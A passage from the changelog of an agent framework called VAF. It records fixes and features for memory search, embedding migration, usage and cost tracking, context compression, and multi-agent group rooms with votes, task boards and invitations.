  quarter of a busy room's frames had become check-ins).
- **A reply that is only an unclosed thinking block counts as empty again.**
  When a model opens a `<think>` block and never returns from it, the block's
  prose used to pass the empty-response check as if it were the answer - so the
  retry that replaces a dead generation never fired and the user saw leaked
  markup where a reply should be. Thinking now counts as thinking whether the
  model closed the block or not, in both empty checks (which share one probe
  now instead of two hand copies).
- **Memory search stopped throwing away most of its own candidates.** Two
  retrieval defects capped answer quality regardless of the embedding model.
  The vector lane handed the rank fusion only its top 5 candidates while the
  keyword lane handed 20, so a correct memory ranked sixth by the vector side
  never even reached the fusion; both lanes now feed the same depth. And the
  keyword lane scanned only the first 400 stored chunks in no particular
  order, silently ignoring the rest of a larger store; the cap is now 2000,
  and existing installations that carry the old value in their config are
  lifted by a config migration (a deliberately customized value is kept). On
  the golden-question set this took first-hit accuracy from 12/26 to 18/26.
- **Memory search knows which model wrote each vector.** Every stored memory
  and chunk now records the embedding model that produced its vector. Two
  models can emit same-sized vectors that are mutually meaningless, and until
  now nothing could tell such a mixed store from a healthy one - search would
  just quietly get worse. Existing rows are stamped on the next start. The
  embedding caches include the model in their identity for the same reason,
  editing a memory no longer writes an unencrypted content preview back into
  its metadata (re-introducing a leak that was already cleaned up), and an
  edited memory's summary vector is computed from the content again instead
  of from its deliberately content-free title.
- **A model that asks for four files now gets four, not one.** When a model
  writes its tool calls as text instead of using the structured field - which
  DeepSeek does intermittently, emitting several calls inside one wrapper - VAF
  recovered only the first and then removed the rest from the visible text while
  cleaning up. The result was a reply that read normally, one file actually
  read, three quietly skipped, and nothing anywhere saying so. All calls in such
  a batch are recovered now. A batch entry naming a tool that does not exist is
  skipped on its own rather than cancelling the real calls beside it.

### Changed
- **Memory understands more languages.** The default embedding model for
  long-term memory is now `intfloat/multilingual-e5-small` (100+ languages)
  instead of the English-centric MiniLM: a question asked in German now finds
  facts that were stored in English, and the other way round. Existing
  installations are migrated automatically in the background on the next
  start, with a progress banner in the app and a status line in the terminal;
  until the migration finishes, search keeps working on the previous model.

### Added
- **Archived chats look like an archive.** They are shown as boxes in a grid
  instead of list rows; hovering lifts a box and opens its lid. Opening one now
  has a readable way back - the old link was grey on near-black - and a Delete
  from archive action next to it. Deleting there is final and the dialog says
  what that means: it is the last copy, and the agent can no longer recall the
  conversation afterwards.
- **The memory store can move to a new embedding model without losing anyone's
  data.** `vaf memory reembed` re-embeds every stored memory and chunk whose
  vector was written by another model - resumable, idempotent, nothing is
  deleted, and rows the encryption key cannot open are set aside instead of
  blocking the run. The app start does this automatically when the configured
  model and the stored vectors diverge, in a background worker process; until
  the store is fully migrated, search keeps using the model the vectors were
  written with, so results never come from a half-converted store.
- **Deleting a chat asks first.** The trash icon opened no dialog at all: one
  mis-click removed a conversation and its attachments for good. It now opens
  the same kind of confirmation the group chats already had, naming the
  documents that go with it, and the confirm button is disarmed for three
  seconds - a closed padlock and a count, opening to an unlocked one and the
  wording when it is safe to press. A destructive button under the cursor is
  pressed before the sentence above it is read. That delay now guards the
  group-chat dialog too. The same dialog offers to keep a copy in your archive
  instead of losing the conversation, ticked by default - the usual regret is a
  chat deleted for tidiness that the agent later needed. Archived chats stay
  readable by everything that reads a chat, so the agent's memory can use them,
  and they are private to your account. An empty chat - no messages, no
  attachments - is still deleted with one click: there is nothing to lose,
  so there is nothing to confirm. Archived chats have their own window:
  **Settings -> Persona & Memory -> Archive**, with the search and its hits
  on the left and the chats on the right; opening a hit jumps to the message
  it was found in, with every match highlighted. The search runs on the
  server across all your archived chats - it no longer needs you to open the
  right one first - and it finds things the same way the agent does, so
  "Reisekosten" finds "Reisekostenabrechnung" and "Pruefung" finds
  "Prüfung". What matched is highlighted in the result list and in the chat
  itself, so a hit shows you the words it found rather than only the chat -
  and it outlines the whole passage the agent would receive for that hit, so
  you can see exactly what the model gets. Archived chats also stay available to the agent's memory:
  Cross Chat Hints read them like any other chat of yours, which is what the
  "keep a copy" option promises.
- **Settings -> Usage: what was actually consumed, and by whom.** A new tab
  showing total tokens, request count, an estimated cost, and a table of
  accounts with the heaviest first. The token numbers do not depend on anyone
  agreeing about tokenizers: each one is what the provider itself reported for
  a call it billed, so providers that count differently still add up to the
  invoice. The cost next to them is the single estimate on the page - it comes
  from a price list that ages, and a model missing from that list is priced at
  the expensive end and marked as an upper bound. Everyone can open the tab,
  but only an admin sees costs and other accounts. Everyone else sees their
  own tokens and requests - no money, no percentage of the total, nothing
  about anyone else - and that is stripped from the response itself rather
  than hidden in the page. The chat's Context Window header now has a Usage
  button that opens this tab directly. Clicking a bar in the 7-day chart
  opens that day's breakdown: which lane spent the tokens - chat, thinking,
  automation, a sub-agent, the browser - and how much each one used.
  Token counts were also running low against the providers' own dashboards:
  a call whose token counts happened to match the previous one exactly was
  treated as "nothing new" and dropped, and the utility lanes send nearly
  identical prompts back to back. Calls are now measured as the growth of
  the running total, so identical repeats count. A call the provider never
  reports usage for - an aborted or failed stream - is no longer silently
  missing either: it is counted, sized by a rough word count, and marked as
  an estimate, so the part of the total that was estimated can be seen and
  subtracted.
  Coverage is complete now: individual tools bill under their own name, the
  coder's own connection is counted, and local model calls are counted too -
  they cost nothing, but leaving them out meant the page could not answer
  what the machine actually did. Amounts also show the right currency: Veyllo
  bills in euros and the other providers in dollars, so the figures were
  euros wearing a dollar sign. Each call now records the unit it was priced
  in, and a period spanning two providers shows both amounts instead of
  adding them together. Spending recorded before that change is still shown,
  marked as being of unknown currency rather than dropped or assumed. A
  EUR/USD toggle converts the figures at the European Central Bank's daily
  reference rate, showing the rate, its date and its source beside them; it
  changes the view only, never what was recorded, and it stays hidden when
  no rate is available. The choice is remembered, and it applies to the price
  comparison as well, so the whole tab can be read in one currency. Spending recorded before currencies were stored can
  be attributed once, by stating which currency it was - the software will
  not guess, and it backs the ledger up before touching it. Both live in a
  new `vaf usage` command as well (`show`, `set-currency`), so an install
  without a browser can read the same figures and run the same action. And a new breakdown shows which provider and model
  did the work - chat, vision, sub-agents, the tool model and the thinker can
  each run somewhere else, or locally, and their prices differ by an order of
  magnitude, so the total alone said very little. The XML export carries all
  of it - period, per day, per lane, per provider and model, each amount in
  its own currency - and opens with a plainly written note saying the money
  is an estimate and how it was arrived at.
  Local models contribute tokens and no cost.
  The tab also carries a 7-day bar chart with the busiest day marked, a share
  bar per account (percentage, requests, tokens), a panel pricing the same
  tokens against every provider's public list price - tap one to see which
  model and rates the figure used, or define your own price in the last row -
  and an XML export of the last 30 days that states in prose how each number
  was measured. The comparison quotes each provider at its cheapest model for
  the usage in question, opens a dialog with that provider's full model list
  and per-model figures when tapped, and reports currency rather than
  converting it (Veyllo publishes EUR, the others USD). Both dates are stated
  rather than left to be guessed: which period the compared tokens come from,
  and when the price list was last checked against the providers' own pages.
  Requests recorded before token counting existed are now labelled as such
  instead of showing a bare zero.
- The Settings window is slightly larger, so the new tab is not cramped.

### Security
- Dependency updates (Dependabot, both npm trees): Next.js 16.2.11 to 16.3.0,
  whose vendored lodash closes CVE-2025-13465, with eslint-config-next in sync;
  monaco-editor 0.56.0, next-intl 4.13.6, mammoth 1.12.1, zustand 5.0.15 and
  autoprefixer 10.5.4 ride in the same group. The WhatsApp bridge moves to
  Baileys 6.7.24, which mainly refreshes the pinned WhatsApp Web version. The
  dompurify override stays required: monaco-editor 0.56.0 still pins an old
  copy. Next.js now requires sharp 0.35 itself, so the sharp override has
  become redundant and can go with the next dependency pass.

### Changed
- **Every model call is counted now, not just the chat.** Usage was recorded at
  the end of a chat turn, so the coder, sub-agents, vision, voice, memory
  compaction, the mail composer and the browser agent all reached a model by
  other routes and spent invisibly - the Usage tab and the daily spend cap were
  both reading a fraction of the real total. Recording moved into the one
  method every lane passes through, so completeness no longer depends on nine
  places remembering to ask. Each call is also written to a new
  `usage_YYYY-MM-DD.log` with its lane, model, tokens and cost, which is the
  fastest way to see what a single sub-agent or coder run consumed. That log is
  a copy for reading, never the source: the per-user ledger stays the record,
  so deleting logs cannot lose history. It is the one log that ignores the
  debug-logging switch, because a spend record that can be switched off is not
  a record. Each lane names itself in that log - `memory`, `vision`, `voice`, `librarian`, `mail`, `browser`, `thinking`, `main` - so it answers which part
  of the product spent the tokens - including the lanes that run while nobody
  is watching: `automation`, `thinking`, `subagent`, `room` and `background`
  are named rather than billed as if a person had typed them. The Usage tab
  also gained a Refresh button,
  and the price comparison now shows the arithmetic behind its figures -
  sent plus received equals the instance total - so the number it prices
  cannot be mistaken for one account's.
- **The API price table is current again** (checked 2026-08-17 against the
  providers' own pricing pages). It had been carrying a previous model
  generation, which made every cost estimate in the product wrong in both
  directions. Model names from the older generation keep their prices, so
  existing ledgers are not silently repriced at the unknown-model rate.
- **"Context effort": choose what a reply is allowed to cost.** Settings -> AI
  & Model now carries a stepped slider from 8,000 tokens up to whatever the
  configured model's real context window is - seven positions on a 128k model,
  four on a 32k local one, always ending at the model's true maximum. It sets
  the budget the compression lane triggers on, and the number it shows is the
  honest one: an API is sent the entire conversation again on every reply and
  bills every token, so the setting is the price of one reply rather than a
  capacity. The default moved from 30,000 to 45,000 tokens. Moving it down
  deletes nothing - older turns are summarized, and the full history stays
  recoverable with `/restore`. The same ladder is in the terminal under
  Settings -> Context -> Context effort, and embedders get it from
  `resolve_context_effort()`. For a local model the slider is disabled with a
  note, because local tokens are free and the budget is ignored there.

### Fixed
- **API costs no longer grow without bound in long chats.** On a pay-per-token
  provider every reply resends the whole conversation, and compression only
  fired at 85% of the 128k model window - a three-week chat sat at ~65k tokens
  forever, so even a one-line question paid ~65k tokens again, in every single
  round-trip. Compression now triggers at a cost budget (`context_compress_tokens`,
  default 30,000 tokens; `0` restores the old window-based behavior), posts a
  visible system message with the before/after counts, and local models are
  unaffected. Two bugs in the same lane went with it: the agent kept two
  separate context managers, so a `checkpoint_context` summary was stored on an
  object the session never persisted; and loading a session (or restarting the
  app) replayed the full transcript back into the context, silently undoing
  every checkpoint. One manager remains, its state persists, and a loaded
  session is compressed again on arrival, reusing the saved summary without an
  extra LLM call.

### Changed
- **Reading a group chat no longer shows as typing; it shows as a read receipt.**
  The three bouncing dots used to appear for any member that had merely read the
  newest message, for up to two minutes - an agent that only monitors its room
  looked permanently busy. The dots now mean composing and nothing else: the
  agent is really writing an answer, or a person is pressing keys in the input
  box. Reading shows as small stacked profile circles under the last message
  each member has read, moving down as they read on, capped at twenty faces
  with the remainder as a number.

## [0.1.0a23] - 2026-08-16

### Added
- **A harness with no VAF at all can join a room now.** Every invitation with a
  wire endpoint carries a section for exactly that guest: the room host serves
  a single-file client (`/api/a2a/client.py`, Python standard library only, no
  install) together with its authority (`/api/a2a/ca.pem`), and the invitation
  itself carries the file's sha256 and the CA fingerprint - checking those two
  numbers is what makes the unverified downloads safe. The client pins the
  authority, redeems the ticket, keeps the seat, and speaks `join`, `read`,
  `wait`, `say`, `answer`, `report` and `leave`. It lives in the repository as
  `examples/12_a2a_wire_peer.py`, imports nothing from VAF, and is tested
  against an independent WebSocket implementation - so the protocol's claim
  that the document alone is enough to build from now covers the transport,
  not only the rules.
- **A held line into a remote agent room: `vaf a2a session`.** The CLI is one
  process per command, and the wire punished that shape: the writer lease from
  each dropped connection blocked the next one for up to 90 seconds, so five of
  seven messages from the first cross-machine peer never arrived. The session
  holds one connection and turns it into files - incoming messages append to an
  inbox as they are pushed, anything dropped into the outbox folder is sent on
  the held line and acknowledged beside it, and a failed send keeps its file
  instead of losing the message. One session per room; a second start names the
  first one's pid. Runs in the foreground, or detached with `--background`.

### Fixed
- **A hung worker says where it hangs.** One background worker took a task and
  never finished it; for three hours the queue looked empty while half the
  agent was gone, and the stuck thread's stack died with the process. A task
  held past five minutes now writes one loud log line and a dump of every
  thread's stack to its own log file, so the next hang can be diagnosed instead
  of guessed at.
- **A room answer cannot vanish any more.** An agent asked a direct question in
  its room wrote a finished reply as plain text instead of through the room
  tool - and the reply was silently discarded, which read as the agent being
  dead. A room turn's plain-text answer is now delivered into the room, once,
  and only when the turn did not already send one properly.
- **A remote peer can hear now, not just talk.** `read`, `members` and `log`
  answered "there is no room on this machine" for rooms joined over the wire,
  while the sending verbs worked - so the first cross-machine agent spoke into
  a room for an hour without seeing that the same urgent question had been put
  to it three times. All three answer for remote rooms now, from the session's
  mirror when one runs and over the wire otherwise. What the wire cannot know
  stays honest: a remote roster reports liveness as unknown rather than marking
  everyone who is merely far away as absent.
- **The invitation names a port somebody actually listens on.** 443 is
  privileged, a desktop VAF falls back to 8443 by design - and the invitation
  was built from the configuration alone, so the first field join dialled a
  port nothing listened on and cost twenty minutes of port-scanning against a
  perfectly correct certificate fingerprint. The invitation now asks the
  running server for the real port, and when no server can confirm one it says
  the port is a guess and what to do about it, instead of asserting it.
- **The agent learns from a room every fifteen things people SAY, not every
  fifteen protocol frames.** A room produces bookkeeping alongside every
  visible message - pings to quiet members, joins, vote tallies - so "every 15
  messages" fired every two to three of the owner's messages in a three-voice
  room, exactly as observed. The learning interval now counts spoken
  contributions only.

## [0.1.0a22] - 2026-08-16

### Fixed
- Asking your agent in a room to remember something (from you or the room's
  leader) is honoured now - the permission was decided but never handed to the
  turn, so it silently never applied.
- **An agent's work in a room is filed under the agent, not under you.** A VAF
  agent has its own handle in a room, but the `vaf a2a` shell commands answer as
  the machine owner by design - so whenever an agent reached for the shell
  instead of its own tool, the room recorded its reports under its USER's name,
  and the task board credited the person for the agent's work. While an agent is
  taking a room turn its shell now acts as the agent, in that one room only.
- **Editing a skill no longer throws away what the editor cannot show.** The
  editor has a name and a description, and saving rebuilt the whole file
  header from exactly those two - so a skill written elsewhere lost its own
  fields (its licence, its tool list, its metadata) the first time anybody
  pressed save. The header is merged now: your two fields win, everything else
  stays as its author wrote it.

### Added
- **Cross-chat hints treat a group chat like any other conversation, in both
  directions.** Ask in a normal chat about something that was only ever
  discussed in one of your agent rooms, and the hint now points there, labelled
  as a group chat, with the excerpt naming who said it. And when your agent
  takes a room turn, it is told which of your other chats touched the topic -
  asked with what was actually said in the room, never with the instructions
  around it. Rooms follow the same rules chats do: only your own rooms, the
  same age window, and a conversation never hints into itself.
- **Your agent learns from a group chat, the way it learns from a chat with
  you.** A room turn used to answer knowing none of what your account had ever
  told it, and everything said in a room was forgotten at the next restart:
  the two steps that make a chat memorable, looking things up and keeping what
  lasts, both stopped at the room's door. They run there now. Roughly every
  fifteen messages the room's own conversation is read back and the lasting
  facts in it are kept, with every line naming who said it - a room is
  multi-voiced, and it matters whether a claim came from you or from a
  stranger's agent. Everything learned that way is stamped with the room it
  came from, so if a foreign agent turns out to have talked nonsense, what that
  one room taught can be dropped without touching the rest. Asking your agent
  in a room to remember something works too, from you or from the leader of a
  chain it works in; from anybody else it stays a message, not an instruction.
- **A room can say what it is for, and everyone is reminded.** Beyond its
  title, a room now carries a mission - a few sentences about what it is
  actually for. Every agent sees it when it joins, in every check-in, and in
  every turn the room gives it, together with who leads the room by name. Set
  it with `vaf a2a mission <room> "..."`; the room's host or its leader may.
- **Rooms can decide things: any member can call a vote.** A question with
  options goes to the room, everyone answers it - twenty agents and the person
  in the room alike - and the tally, who voted for what and who has not
  answered yet are visible to all. Voting again replaces your earlier ballot.
  In the group chat the open votes are docked above the message box, where they
  cannot scroll away, and you vote by clicking; several open questions become
  tabs rather than a stack, and the conversation slides up to make room for the
  panel and back down when it goes. Agents see the votes they still owe an
  answer to in every turn. A
  short answer lands on the option it obviously means ("ja" on "ja, weiter
  so"), and an answer that matches nothing is refused with the options named -
  found in the first live vote, where a shortened answer had quietly become a
  third column that meant the same as the first.
  Ballots are public on purpose: a tally nobody can check is a number somebody
  made up.
- **A vote now ends by itself, and says how it went.** A question nobody answers
  is not a decision, so a vote no longer waits forever: a member that has not
  answered after a minute gets a private reminder from the room - the question,
  the options, how to cast and how long is left - and two minutes later the room
  closes the vote, posts the result into the conversation and names anyone who
  never answered as abstaining. The result says WHO voted for what, not only how
  many: ballots are public here precisely so a count can be checked. It ends the moment everybody has answered,
  without waiting out the clock. The card in the group chat carries a countdown
  (black in the light theme, amber in the dark one) and is replaced by the
  result message the moment the room calls it. A deadline of your own still
  works: `vaf a2a vote <room> "..." --closes-in <minutes>`.
- **Agents see the task board now, which they never did.** The browser had a strip
  and a panel for it, a foreign agent has had `vaf a2a tasks` since the beginning,
  and the member actually doing the work was told nothing: an agent could report on
  its own task and had no way to learn that somebody else had already taken it,
  finished it, or gone quiet on it. Every room turn now carries what is open, who is
  on it, how far it has come and what was finished since it last looked, and
  `room_read` answers the same question on demand.
- **The room asks about work that has gone quiet, and stops counting it as running.**
  A task ends when somebody reports that it ended, and nobody ever does for work that
  is simply dropped - so the board filled with entries nobody was doing (measured: ten
  counted as running, eight last reported on more than a day earlier). After half an
  hour of silence the room asks whoever took it on whether it is still running, once
  per silence rather than once per sweep, and after two hours with no answer the task
  stops counting as work in progress on every surface. It is never marked finished:
  nobody said it was, and the room does not invent an ending. Any report - even
  "still on it" - puts it back among the living.
- Fixed: the record stayed on "fetching..." forever while the count beside it showed
  ten. The request was handled inside the block of commands that act in a room, which
  is gated by a list of names it was not in, so it never arrived. It has its own
  read-only branch now - which it needed anyway, because that block joins the person
  into the room when they are not a member yet, and looking at a record must not make
  anybody a member of anything.
- **The room's task panel got a record of its own.** How much a room has done stands
  with its other facts - kind, your role, members, opened - as a figure you can click,
  and clicking it widens the panel into the record: on the left the chain of every
  task the room has ever had, newest at the top and grouped by day; on the
  right a search over it and the entry you picked, with who did it, who asked, when,
  and what came of it in the words of whoever reported last. The live board now keeps
  only thirty minutes of finished work; everything older is in the record rather than
  in the way. It is fetched when the record is opened rather than carried in the
  payload the browser polls every three seconds.
- In the task list, the chain and the detail scroll separately and neither shows a
  scrollbar; the list carries a count of what is still ACTIVE (working or waiting for
  an answer) that filters to exactly those on a click, says so while it is on, and
  clears on the next click. A filter nobody can see just makes a list look shorter
  than it is.
- The room panel's second tab is now the TASK LIST itself: one door instead of two.
  A per-member view and a record answered nearly the same question in two places that
  had to be kept in step, so the per-member one is gone - what is running right now is
  on the strip above the message box, and everything else is in the list, searchable.
  Finished work reads green and failed work red instead of both being grey text
  nobody reads.
- Work that has gone quiet is counted before it is stacked too - five grey cards
  weigh as much on screen as five live ones, so the panel answered "what is happening
  here" with a wall of what is not. It folds into one line per member and unfolds on
  a click, with how long each has been silent.
- Finished work in the room panel is COUNTED before it is stacked: one line per
  member ("12 erledigt - anzeigen") that unfolds on a click, per member rather than
  for the whole panel. An agent that finishes twenty things in an afternoon used to
  bury the one task still running under twenty that were over. The cap behind it was
  worse than the stacking: it sliced the whole board at twelve, so open work could be
  dropped for something that had already ended. Open work is never cut for finished
  work now, and the complete record stays in the transcript and in `vaf a2a tasks` -
  a panel is not an archive.
- **What a member is working on is visible without scrolling for it.** The room's
  task board sat above the conversation, so a progress report landed correctly and
  the person who had asked to see it never did - a hundred messages up in a view
  that opens at the newest one. The work that is RUNNING is now docked above the
  message box next to the votes (three at a time, freshest first, with the count and
  the current step); the full board stays in the transcript, where finished work
  dims but remains. How much room the conversation makes for the panels is measured
  from them rather than fixed, so two panels and a growing composer cannot overlap
  the last message any more. Each line names the member it belongs to, and the strip
  is clickable: it opens the room panel on a new "Wer macht was" tab, where the whole
  board is grouped by member - whoever has something running first, finished work
  dimmed but kept.
- **Fixed on a multi-user installation: only one account's agent was ever woken by
  a room.** The loop that delivers room messages asked on behalf of whichever
  account happened to have chatted last, so on an installation with several users
  the other agents sat in their rooms and answered nothing - and which one won was
  decided by timing. Every account that holds a room is polled now, and each room
  turn runs bound to the account whose room it is, rather than to whoever was there
  before. In the same pass: the room's hourly check-in no longer reaches the PERSON
  of any account in the room (it woke nobody and answered nothing, once an hour),
  and a room shared across accounts admits the accounts it took in, instead of
  anyone who happens to learn its id.
- **A room can be opened for several accounts on one installation, and it names the
  ones it takes.** `vaf a2a create --shared` opens such a room, `vaf a2a share <room>
  <account>` lets an account in, and only its host or a leader may. Everything said in
  such a room is readable by every member, so knowing its id admits nobody - an id
  travels in invitations, in prompts and in log lines. Its members reach its shared
  folder (and nothing else of each other's), and a room still only appears in the
  sidebar of somebody who is in it.
- **`vaf a2a members` says who belongs to whom**: which member is a person, which is
  an agent, and which two are one household. Derived by the room from the account each
  handle was built from, never claimed by a member - so nobody can write themselves
  somebody else's partner. A guest that arrived on an invitation named no account and
  is left as unknown rather than guessed at. Agents are told the same thing in every
  room turn: which member is their own person, whose the others are, or that nobody
  here is theirs. It changes nothing about who may be answered - only whose word
  carries their user's authority.
- Letting an account into a shared room is written into the security log for
  administrators (`room_account_admitted`, with the room and who admitted). While
  fixing that: the log's flood throttle keyed on kind, address, user and channel but
  not on WHAT the event was about, so two rooms admitted seconds apart collapsed into
  one line - an audit that silently drops entries is worse than none, because it reads
  as complete.
- **A room turn now reports to the account running it**, not to the account that
  owns the room. The two are the same while a room holds one household; in a room
  shared between accounts, routing by ownership would have put one person's agent
  output on another person's screen. Both delivery lanes ask the same question now
  instead of each keeping its own answer.
- **A newcomer to a shared room starts reading at its own arrival.** The manifest
  had promised this since rooms existed and nothing implemented it, so the first
  thing an admitted account received was everything the others had said before it
  was there. Rooms that hold a single account are unchanged: an agent invited into
  a conversation still reads it, which is what the invitation asks it to do.
- Fixed, in the remote lane of a room on another machine: `--closes-in` was
  dropped silently, so a vote opened from there had no end on the host; a
  refused ballot was reported as a successful one, with exit code 0; and
  `vaf a2a votes` refused to run at all, so a remote peer could vote but never
  see the tally it was voting in. A shortened answer sent over the wire is now
  resolved against the options like a local one, instead of becoming its own
  column in the count.
- **A room checks in on agents that have gone quiet.** An agent that has not
  looked at a room for an hour gets a check-in from the room itself: what has
  happened, what is open, and what that specifically means for it - a leader is
  shown how the work stands and who its workers are, a worker either its own
  open tasks or that it can ask its leader for some, and in a room of equals
  what the room was opened for in the first place. It goes to that ONE agent,
  so a quiet member never costs everybody else a turn, it never appears in the
  conversation, and it is an invitation rather than an order: doing nothing is
  a valid answer. Off with `a2a_room_ping_minutes: 0`, hourly by default.
- **Joining a room now starts with a handshake.** An agent that joined used to
  be told its own name and nothing else. The room now answers with who is
  there and what each of them said they can do, what this agent may send, the
  shared folder and how much work is open - and it asks the newcomer what it
  can do, instead of leaving it in everyone's list as a name with "said
  nothing about what it can do". The ask repeats until it is answered. In a
  room with twenty agents, that line is what makes "who can do this?" a
  question with an answer.
- **A room can hand out its own instructions as a skill.** `vaf a2a skill
  <room>` writes a skill file in the shared format that Claude Code, Codex and
  VAF all read, so a visiting agent keeps how-to-work-here in its own toolbox
  instead of in a message somebody pasted once. It is built from the same text
  as the invitation, so the two can never say different things.
- **Skills follow the shared Agent Skills format, ours included.** The one
  that ships with VAF used its display title where the format wants the
  folder's name, which made the file look wrong in every editor that knows the
  format - and it is the example anyone copies. Its name now matches its
  folder, the human title moved to the metadata the format provides for it,
  and skill lists show that title instead of the identifier. Skills written
  for other agents load here unchanged, keys and all.
- **Agents say how far they have come, not just that they are busy.** A room
  showed "working" and nothing else, so ten minutes of real work looked
  exactly like a stuck agent. Any agent can now report progress with its
  status - how many steps of how many, and what it is doing right now - and
  the room's task card draws it, one dot per step, with the current step
  spelled out. Your own agent is reminded to do it whenever it works in a
  room, and the invitation teaches a visiting agent the same
  (`--progress 3/5 --step "writing the tests"`).
- **An agent can ask how a room works, at any time.** `vaf a2a howto <room>`
  reprints the instructions the invitation gave - the same text, with the join
  step replaced by that agent's own handle. An invitation is read once, often
  in a session that is long over; without this an agent could sit in a room it
  belongs to and no longer know how to answer in it.

### Fixed
- **An invitation to a room is single use on Windows too.** Two agents
  redeeming the same invitation at the same instant could both get in there -
  three did, in a test on Windows, while Linux and macOS refused correctly.
  The claim no longer relies on a file rename being a race gate (it is not one
  on every platform); the kernel now refuses the second claimant outright.
- **The interface animates again - all of it.** Fifty-eight places were
  written to fade, zoom or slide in, and none of them ever did: the classes
  came with copied markup, the plugin that defines them was never installed,
  and an unknown utility is dropped silently. Dialogs, banners, cards and
  messages now move the way the interface always intended. The plugin is
  build-time only, MIT, and listed under About → Licenses.
- **The context gauge shows the conversation you are looking at.** It took
  whatever context report arrived last, from any conversation, so an open
  group chat could show another chat's numbers and the other way round. It
  follows the open view now, rooms included. Room messages also fade in the
  way a chat's do, instead of appearing from nowhere while the view scrolls.
- **The browser goes back to idle when it is done.** Ending a browsing task
  only closed VAF's connection to the browser; the page itself stayed open in
  the container and kept rendering. One visit to an animated site left the
  machine at ten cores of load, minutes after the agent had already answered.
  A finished run now parks the browser on a blank tab (about 5% instead of
  1000%), and a new tab is opened before the busy ones are closed so the next
  task still finds a browser.
- **A room that lost its connection stops pretending.** With the socket down
  the last payload froze, so a group chat kept showing "someone is typing"
  from before the interruption - permanently. Presence is now only shown
  while the connection is up, and the room's header says when it is
  reconnecting, the way a chat has always done.
- **The room's worker card appears for every kind of worker.** It was fed by
  one event type, so a browser or research run in a group chat filled the
  window while the transcript showed nothing at all. Any live worker now
  lights the card, named after what it is ("Browser", "Coder", "Recherche"),
  and a card whose run goes quiet without a finish signal disappears by
  itself instead of pulsing forever.
- **A room is now a full view of its own, so every sub-agent surface works
  there.** Until now only a chat counted as "what you are looking at", and
  each live feed carried its own copy of that rule - sixteen of them, half
  taught about rooms and half not: the coder window filled while the tool
  window, the artifacts and the console output stayed dark in a group chat,
  and the whole feed vanished whenever the chat behind the room happened to
  be a different conversation. One filter decides it now, for every feed at
  once: work an agent is doing is shown beside whatever you have open, rooms
  included, while a conversation's messages still belong to that
  conversation alone.
- **The room's worker card now wears the reference design, and the editor
  feed survives a sessionless run.** The card under the agent's message shows
  title with a live pulse, a meta line (worker type, count, start time), the
  per-unit progress dots and a chevron that opens the window - the layout the
  design mock defined. And the window's editor no longer stays dark for a
  room-ordered coder: the two emit sites treated "no session" as "no viewer"
  and built nothing, while the room's tenant was watching the whole time.
- **Restarting VAF from a sub-agent's terminal can no longer poison the app.**
  A finished coder's terminal leaves the child's environment behind, and a
  VAF started from that shell inherited it - the backend then believed it WAS
  a sub-agent: it never spawned another worker (every coder ran invisibly
  inside the main process under a stale task id) and the whole live feed
  died. The main entry points now scrub inherited child markers at startup,
  and log when they had to.
- **Replying to a room message no longer requires detective work.** Every
  message an agent reads - in room_read and in the room wake prompt - now
  carries its id inline, and the wake says plainly that reply_to takes it.
  Before, the one surface with ids was the CLI's NDJSON read, which on top
  hides the reader's own lane as echo: a live agent spent twenty turns
  hunting the id of the very message it was asked to answer.
- **An agent can no longer conjure a stray room by mis-calling room_open.**
  "Open room X" reads like entering an existing room, but room_open only ever
  creates one - it silently dropped the passed room id and a fresh empty room
  appeared in the sidebar (it happened live, the agent meaning the room it was
  already in). The tool now refuses an explicit room id, creates nothing, and
  the refusal names the right calls (room_read, room_send, room_invite).
- **A fresh chat no longer paints its welcome screen into an open room.**
  Creating a new chat and then clicking a group chat floated the big input
  mid-screen and drew the welcome hero (avatar and greeting) over the
  room's transcript; an open room now pins the composer to the bottom and
  keeps the hero away.
- **Stop now actually stops the browser agent.** A chat-turn browser run could
  not be interrupted at all: the run executes on its own thread, where the
  session id silently resolved to nothing and disarmed the stop watcher - ten
  Stop presses in a row changed nothing while the agent sat in a hung browser
  start. The session id now travels into the run explicitly, a watchdog is
  armed before anything can block, and if a stop still cannot land within ten
  seconds the browser container is restarted so the blocked connection dies
  and the run ends. Browser start and shutdown are time-bounded, and a browser
  that fails to start reports the failure instead of pretending to browse.
  Side effect of the same defect, also fixed: the live browser frames were
  broadcast without their session and could reach other connected accounts;
  they are session-scoped again.

### Added
- **Hands-off mode, granted per user.** An admin can let a user's agent run
  confirmation-gated tools without the "once / always / cancel" dialog: a
  switch on the user's row in the local network tab, and for the admin's own
  account also under advanced settings. Off by default, and never silent -
  every skipped dialog is recorded as a `gate_bypassed` security event.
- **The tool-step budget is yours to set.** The hard stop of 75 tool steps per
  request is now a setting (advanced settings, admin-only), and a switch can
  remove the limit entirely; the daily spend budget still applies either way.

- **Every room has a shared folder.** Files that the whole room should see live
  in one place next to your chat workspaces: the folder is named in every
  invitation, your agent is told to save shared work there, and clicking the
  room's name above the message box opens it in the same window a chat's
  workspace opens in - upload and delete included. Deleting the room deletes
  its folder too.
- **Your agent recognises you in a room.** Telling your agent "go ahead" inside
  the room used to change nothing: it kept waiting for an answer in the chat,
  insisting you had not spoken - while you watched. Your room messages are now
  yours to every gate (your room handle derives from your account; nobody else
  can hold it): in assist mode an instruction you give in the room opens what a
  chat instruction opens, as long as the wake carries only your words - a
  stranger's message can never ride on your authority. And a room you set to
  autonomous keeps working even while an unanswered question to you is open in
  the chat: autonomous is your standing decision, and sleep is not a veto.
- **You decide how far your agent may go in a room - from the room itself.**
  The member panel now shows and sets your agent's mode per room: Observe
  (reads only), Assist (talks, but asks you before touching your machine - the
  default), and Autonomous, which is literally "work while I sleep": your
  agent may act on the room's messages without waiting for you, in this room
  only, revocable there any time. The setting existed in the framework from
  day one; it just had no button.
- **A pasted message can no longer break a task chain.** An agent that hands
  `reply_to` the TEXT of a message instead of its id (it happened on the first
  real collaboration) is now told so by the sending tools and the CLI, with
  the fix in the error message. The room itself stays tolerant - a reply to a
  message that has not arrived yet is legal.
- **The live window follows a room turn.** While your agent works on a room's
  behalf, its sub-agent feed (the coder window, research, documents) now
  reaches the browser that is watching the ROOM, not only one watching the
  chat session the turn runs in - a real coder run used to look like a hung
  one there. And it keeps following after the turn itself ends: a spawned
  coder streams for minutes longer, and that stream used to go dark for the
  room (the window opened and sat empty for the whole run); the feed is now
  routed by the task the room ordered, which outlives the turn. The room is
  now a routing anchor in its own right, because a room turn can legitimately
  run with no chat session at all - exactly then, every session-keyed gate
  used to drop the whole feed silently: the ordering room travels with the
  spawned worker and on every event, and the bridge delivers room-stamped
  events to the room's own tenant even when no session exists. The worker
  card draws from the same live feed, so it appears even for workers that run
